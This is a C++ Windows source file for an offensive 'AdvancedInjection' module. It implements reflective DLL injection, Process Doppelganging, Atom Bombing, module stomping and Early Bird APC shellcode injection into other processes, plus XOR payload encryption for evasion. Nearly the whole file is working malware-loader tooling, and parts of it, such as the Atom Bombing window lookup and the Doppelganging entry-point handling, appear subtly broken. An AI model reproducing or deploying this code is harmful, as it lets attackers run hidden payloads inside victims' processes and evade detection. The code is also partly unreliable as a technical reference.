#include "advanced_injection.h"
#include "../utils/cross_platform.h"
#include <vector>
#include <iostream>
#include <fstream>
#include <random>
#include <TlHelp32.h>
#include <winternl.h>
#include <wincrypt.h>

AdvancedInjection::AdvancedInjection() {
    std::cout << "[ADVANCED] Initializing Advanced Injection Module" << std::endl;
}

AdvancedInjection::~AdvancedInjection() {
    // Cleanup injected processes and threads
    for (HANDLE hThread : m_createdThreads) {
        if (hThread != INVALID_HANDLE_VALUE) {
            CloseHandle(hThread);
        }
    }
    
    for (HANDLE hProcess : m_injectedProcesses) {
        if (hProcess != INVALID_HANDLE_VALUE) {
            CloseHandle(hProcess);
        }
    }
}

bool AdvancedInjection::ReflectiveDLLInjection(DWORD processId, const std::vector<BYTE>& dllData) {
    std::cout << "[INJECT] Reflective DLL injection into PID: " << processId << std::endl;
    
    HANDLE hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, processId);
    if (!hProcess) {
        std::cout << "[ERROR] Failed to open target process" << std::endl;
        return false;
    }
    
    // Parse PE headers
    IMAGE_DOS_HEADER* dosHeader = (IMAGE_DOS_HEADER*)dllData.data();
    if (dosHeader->e_magic != IMAGE_DOS_SIGNATURE) {
        CloseHandle(hProcess);
        return false;
    }
    
    IMAGE_NT_HEADERS* ntHeaders = (IMAGE_NT_HEADERS*)(dllData.data() + dosHeader->e_lfanew);
    if (ntHeaders->Signature != IMAGE_NT_SIGNATURE) {
        CloseHandle(hProcess);
        return false;
    }
    
    // Allocate memory in target process
    SIZE_T imageSize = ntHeaders->OptionalHeader.SizeOfImage;
    PVOID remoteImage = VirtualAllocEx(hProcess, NULL, imageSize, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!remoteImage) {
        CloseHandle(hProcess);
        return false;
    }
    
    // Copy headers
    WriteProcessMemorySafe(hProcess, remoteImage, dllData.data(), ntHeaders->OptionalHeader.SizeOfHeaders);
    
    // Copy sections
    IMAGE_SECTION_HEADER* sections = IMAGE_FIRST_SECTION(ntHeaders);
    for (int i = 0; i < ntHeaders->FileHeader.NumberOfSections; i++) {
        PVOID sectionDest = (BYTE*)remoteImage + sections[i].VirtualAddress;
        PVOID sectionSrc = (BYTE*)dllData.data() + sections[i].PointerToRawData;
        
        WriteProcessMemorySafe(hProcess, sectionDest, sectionSrc, sections[i].SizeOfRawData);
    }
    
    // Find reflective loader entry point
    PVOID reflectiveLoader = nullptr;
    IMAGE_EXPORT_DIRECTORY* exportDir = nullptr;
    
    // Look for exported ReflectiveLoader function
    DWORD exportRVA = ntHeaders->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress;
    if (exportRVA) {
        exportDir = (IMAGE_EXPORT_DIRECTORY*)(dllData.data() + exportRVA);
        DWORD* nameRVAs = (DWORD*)(dllData.data() + exportDir->AddressOfNames);
        WORD* ordinals = (WORD*)(dllData.data() + exportDir->AddressOfNameOrdinals);
        DWORD* funcRVAs = (DWORD*)(dllData.data() + exportDir->AddressOfFunctions);
        
        for (DWORD i = 0; i < exportDir->NumberOfNames; i++) {
            char* functionName = (char*)(dllData.data() + nameRVAs[i]);
            if (strcmp(functionName, "ReflectiveLoader") == 0) {
                reflectiveLoader = (BYTE*)remoteImage + funcRVAs[ordinals[i]];
                break;
            }
        }
    }
    
    if (!reflectiveLoader) {
        VirtualFreeEx(hProcess, remoteImage, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        return false;
    }
    
    // Execute reflective loader
    HANDLE hThread;
    if (!CreateRemoteThreadSafe(hProcess, reflectiveLoader, remoteImage, &hThread)) {
        VirtualFreeEx(hProcess, remoteImage, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        return false;
    }
    
    WaitForSingleObject(hThread, INFINITE);
    
    CloseHandle(hThread);
    CloseHandle(hProcess);
    
    std::cout << "[SUCCESS] Reflective DLL injection completed" << std::endl;
    return true;
}

bool AdvancedInjection::ProcessDoppelganging(const std::string& targetPath, const std::vector<BYTE>& payload) {
    std::cout << "[INJECT] Process Doppelganging: " << targetPath << std::endl;
    
    // Step 1: Create transacted file
    HANDLE hTransaction = CreateTransaction(NULL, NULL, 0, 0, 0, 0, NULL);
    if (hTransaction == INVALID_HANDLE_VALUE) {
        return false;
    }
    
    // Step 2: Create transacted file
    HANDLE hTransactedFile = CreateFileTransactedA(
        targetPath.c_str(),
        GENERIC_WRITE | GENERIC_READ,
        0,
        NULL,
        CREATE_ALWAYS,
        FILE_ATTRIBUTE_NORMAL,
        NULL,
        hTransaction,
        NULL,
        NULL
    );
    
    if (hTransactedFile == INVALID_HANDLE_VALUE) {
        CloseHandle(hTransaction);
        return false;
    }
    
    // Step 3: Write malicious payload to transacted file
    DWORD bytesWritten;
    WriteFile(hTransactedFile, payload.data(), payload.size(), &bytesWritten, NULL);
    
    // Step 4: Create section from transacted file
    HANDLE hSection;
    NTSTATUS status = NtCreateSection(
        &hSection,
        SECTION_ALL_ACCESS,
        NULL,
        NULL,
        PAGE_READONLY,
        SEC_IMAGE,
        hTransactedFile
    );
    
    if (!NT_SUCCESS(status)) {
        CloseHandle(hTransactedFile);
        CloseHandle(hTransaction);
        return false;
    }
    
    // Step 5: Create process from section
    HANDLE hProcess, hThread;
    status = NtCreateProcessEx(
        &hProcess,
        PROCESS_ALL_ACCESS,
        NULL,
        GetCurrentProcess(),
        PS_INHERIT_HANDLES,
        hSection,
        NULL,
        NULL,
        FALSE
    );
    
    if (!NT_SUCCESS(status)) {
        CloseHandle(hSection);
        CloseHandle(hTransactedFile);
        CloseHandle(hTransaction);
        return false;
    }
    
    // Step 6: Rollback transaction (file disappears but process remains)
    RollbackTransaction(hTransaction);
    
    // Step 7: Create thread to execute
    CONTEXT context = {};
    context.ContextFlags = CONTEXT_INTEGER;
    GetThreadContext(GetCurrentThread(), &context);
    
    status = NtCreateThreadEx(
        &hThread,
        THREAD_ALL_ACCESS,
        NULL,
        hProcess,
        (PUSER_THREAD_START_ROUTINE)context.Rip, // Entry point from payload
        NULL,
        FALSE,
        0,
        0,
        0,
        NULL
    );
    
    // Cleanup
    CloseHandle(hSection);
    CloseHandle(hTransactedFile);
    CloseHandle(hTransaction);
    
    if (NT_SUCCESS(status)) {
        ResumeThread(hThread);
        CloseHandle(hThread);
        CloseHandle(hProcess);
        std::cout << "[SUCCESS] Process Doppelganging completed" << std::endl;
        return true;
    }
    
    return false;
}

bool AdvancedInjection::AtomBombing(DWORD processId, const std::vector<BYTE>& shellcode) {
    std::cout << "[INJECT] Atom Bombing into PID: " << processId << std::endl;
    
    HANDLE hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, processId);
    if (!hProcess) {
        return false;
    }
    
    // Find target window in process
    HWND hWnd = NULL;
    DWORD windowProcessId;
    
    // Enumerate windows to find one belonging to target process
    EnumWindows([](HWND hwnd, LPARAM lParam) -> BOOL {
        DWORD* pProcessId = (DWORD*)lParam;
        DWORD windowPid;
        GetWindowThreadProcessId(hwnd, &windowPid);
        if (windowPid == *pProcessId) {
            *(HWND*)(pProcessId + 1) = hwnd;
            return FALSE;
        }
        return TRUE;
    }, (LPARAM)&processId);
    
    hWnd = *(HWND*)(&processId + 1);
    if (!hWnd) {
        CloseHandle(hProcess);
        return false;
    }
    
    // Step 1: Write shellcode to global atom table
    std::string atomData;
    for (size_t i = 0; i < shellcode.size(); i += 2) {
        WORD chunk = 0;
        chunk |= shellcode[i];
        if (i + 1 < shellcode.size()) {
            chunk |= (shellcode[i + 1] << 8);
        }
        
        std::string atomName = "AtomBomb" + std::to_string(i / 2);
        ATOM atom = GlobalAddAtomA(atomName.c_str());
        if (atom == 0) {
            CloseHandle(hProcess);
            return false;
        }
    }
    
    // Step 2: Use SetWindowLongPtr to write ROP chain
    LONG_PTR originalWndProc = GetWindowLongPtrA(hWnd, GWLP_WNDPROC);
    
    // Allocate memory in target process
    PVOID shellcodeAddr = VirtualAllocEx(hProcess, NULL, shellcode.size(), MEM_COMMIT, PAGE_EXECUTE_READWRITE);
    if (!shellcodeAddr) {
        CloseHandle(hProcess);
        return false;
    }
    
    // Step 3: Use SendMessage to copy atoms to target process memory
    for (size_t i = 0; i < shellcode.size(); i += 2) {
        std::string atomName = "AtomBomb" + std::to_string(i / 2);
        ATOM atom = GlobalFindAtomA(atomName.c_str());
        if (atom != 0) {
            // Use GlobalGetAtomName via SendMessage to copy data
            SendMessageA(hWnd, WM_NULL, atom, (LPARAM)((BYTE*)shellcodeAddr + i));
            GlobalDeleteAtom(atom);
        }
    }
    
    // Step 4: Execute shellcode
    HANDLE hThread;
    CreateRemoteThreadSafe(hProcess, shellcodeAddr, NULL, &hThread);
    
    if (hThread) {
        CloseHandle(hThread);
        CloseHandle(hProcess);
        std::cout << "[SUCCESS] Atom Bombing completed" << std::endl;
        return true;
    }
    
    VirtualFreeEx(hProcess, shellcodeAddr, 0, MEM_RELEASE);
    CloseHandle(hProcess);
    return false;
}

bool AdvancedInjection::ModuleStomping(DWORD processId, const std::string& targetModule, const std::vector<BYTE>& payload) {
    std::cout << "[INJECT] Module Stomping: " << targetModule << " in PID: " << processId << std::endl;
    
    HANDLE hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, processId);
    if (!hProcess) {
        return false;
    }
    
    // Find target module in process
    HMODULE hMods[1024];
    DWORD cbNeeded;
    HMODULE targetModuleHandle = NULL;
    
    if (EnumProcessModules(hProcess, hMods, sizeof(hMods), &cbNeeded)) {
        for (DWORD i = 0; i < (cbNeeded / sizeof(HMODULE)); i++) {
            char moduleName[MAX_PATH];
            if (GetModuleBaseNameA(hProcess, hMods[i], moduleName, sizeof(moduleName))) {
                if (targetModule.find(moduleName) != std::string::npos) {
                    targetModuleHandle = hMods[i];
                    break;
                }
            }
        }
    }
    
    if (!targetModuleHandle) {
        CloseHandle(hProcess);
        return false;
    }
    
    // Get module information
    MODULEINFO modInfo;
    if (!GetModuleInformation(hProcess, targetModuleHandle, &modInfo, sizeof(modInfo))) {
        CloseHandle(hProcess);
        return false;
    }
    
    // Parse payload PE headers
    IMAGE_DOS_HEADER* dosHeader = (IMAGE_DOS_HEADER*)payload.data();
    IMAGE_NT_HEADERS* ntHeaders = (IMAGE_NT_HEADERS*)(payload.data() + dosHeader->e_lfanew);
    
    // Check if payload fits in target module
    if (ntHeaders->OptionalHeader.SizeOfImage > modInfo.SizeOfImage) {
        std::cout << "[ERROR] Payload too large for target module" << std::endl;
        CloseHandle(hProcess);
        return false;
    }
    
    // Backup original module headers
    std::vector<BYTE> originalHeaders(ntHeaders->OptionalHeader.SizeOfHeaders);
    ReadProcessMemorySafe(hProcess, modInfo.lpBaseOfDll, originalHeaders.data(), originalHeaders.size());
    
    // Unmap original module sections (keep headers)
    IMAGE_SECTION_HEADER* sections = IMAGE_FIRST_SECTION(ntHeaders);
    for (int i = 0; i < ntHeaders->FileHeader.NumberOfSections; i++) {
        PVOID sectionAddr = (BYTE*)modInfo.lpBaseOfDll + sections[i].VirtualAddress;
        VirtualFreeEx(hProcess, sectionAddr, sections[i].Misc.VirtualSize, MEM_DECOMMIT);
    }
    
    // Map payload sections
    for (int i = 0; i < ntHeaders->FileHeader.NumberOfSections; i++) {
        PVOID sectionDest = (BYTE*)modInfo.lpBaseOfDll + sections[i].VirtualAddress;
        PVOID sectionSrc = (BYTE*)payload.data() + sections[i].PointerToRawData;
        
        // Allocate section memory
        VirtualAllocEx(hProcess, sectionDest, sections[i].Misc.VirtualSize, MEM_COMMIT, PAGE_EXECUTE_READWRITE);
        
        // Write section data
        WriteProcessMemorySafe(hProcess, sectionDest, sectionSrc, sections[i].SizeOfRawData);
    }
    
    // Update entry point to payload
    PVOID newEntryPoint = (BYTE*)modInfo.lpBaseOfDll + ntHeaders->OptionalHeader.AddressOfEntryPoint;
    
    // Create thread at new entry point
    HANDLE hThread;
    if (CreateRemoteThreadSafe(hProcess, newEntryPoint, modInfo.lpBaseOfDll, &hThread)) {
        CloseHandle(hThread);
        CloseHandle(hProcess);
        std::cout << "[SUCCESS] Module Stomping completed" << std::endl;
        return true;
    }
    
    CloseHandle(hProcess);
    return false;
}

bool AdvancedInjection::EarlyBirdAPC(const std::string& targetPath, const std::vector<BYTE>& shellcode) {
    std::cout << "[INJECT] Early Bird APC: " << targetPath << std::endl;
    
    // Create suspended process
    PROCESS_INFORMATION pi;
    if (!CreateSuspendedProcess(targetPath, &pi)) {
        return false;
    }
    
    // Allocate memory for shellcode
    PVOID shellcodeAddr = VirtualAllocEx(pi.hProcess, NULL, shellcode.size(), MEM_COMMIT, PAGE_EXECUTE_READWRITE);
    if (!shellcodeAddr) {
        TerminateProcess(pi.hProcess, 0);
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
        return false;
    }
    
    // Write shellcode
    if (!WriteProcessMemorySafe(pi.hProcess, shellcodeAddr, shellcode.data(), shellcode.size())) {
        VirtualFreeEx(pi.hProcess, shellcodeAddr, 0, MEM_RELEASE);
        TerminateProcess(pi.hProcess, 0);
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
        return false;
    }
    
    // Queue APC to main thread (while still suspended)
    if (!QueueAPCSafe(pi.hThread, shellcodeAddr, NULL)) {
        VirtualFreeEx(pi.hProcess, shellcodeAddr, 0, MEM_RELEASE);
        TerminateProcess(pi.hProcess, 0);
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
        return false;
    }
    
    // Resume thread - APC will execute before main thread starts
    ResumeThread(pi.hThread);
    
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);
    
    std::cout << "[SUCCESS] Early Bird APC completed" << std::endl;
    return true;
}

bool AdvancedInjection::WriteProcessMemorySafe(HANDLE hProcess, PVOID address, const void* data, SIZE_T size) {
    SIZE_T bytesWritten;
    return WriteProcessMemory(hProcess, address, data, size, &bytesWritten) && (bytesWritten == size);
}

bool AdvancedInjection::ReadProcessMemorySafe(HANDLE hProcess, PVOID address, void* buffer, SIZE_T size) {
    SIZE_T bytesRead;
    return ReadProcessMemory(hProcess, address, buffer, size, &bytesRead) && (bytesRead == size);
}

bool AdvancedInjection::CreateRemoteThreadSafe(HANDLE hProcess, PVOID startAddress, PVOID parameter, HANDLE* hThread) {
    *hThread = CreateRemoteThread(hProcess, NULL, 0, (LPTHREAD_START_ROUTINE)startAddress, parameter, 0, NULL);
    return (*hThread != NULL);
}

bool AdvancedInjection::QueueAPCSafe(HANDLE hThread, PVOID apcRoutine, PVOID parameter) {
    return QueueUserAPC((PAPCFUNC)apcRoutine, hThread, (ULONG_PTR)parameter) != 0;
}

bool AdvancedInjection::CreateSuspendedProcess(const std::string& path, PROCESS_INFORMATION* pi) {
    STARTUPINFOA si = {};
    si.cb = sizeof(si);
    
    return CreateProcessA(
        path.c_str(),
        NULL,
        NULL,
        NULL,
        FALSE,
        CREATE_SUSPENDED,
        NULL,
        NULL,
        &si,
        pi
    );
}

std::vector<BYTE> AdvancedInjection::EncryptPayload(const std::vector<BYTE>& payload, const std::string& key) {
    std::vector<BYTE> encrypted;
    encrypted.reserve(payload.size());
    
    for (size_t i = 0; i < payload.size(); i++) {
        encrypted.push_back(payload[i] ^ key[i % key.length()]);
    }
    
    return encrypted;
}

std::vector<BYTE> AdvancedInjection::DecryptPayload(const std::vector<BYTE>& encryptedPayload, const std::string& key) {
    return EncryptPayload(encryptedPayload, key); // XOR is symmetric
}
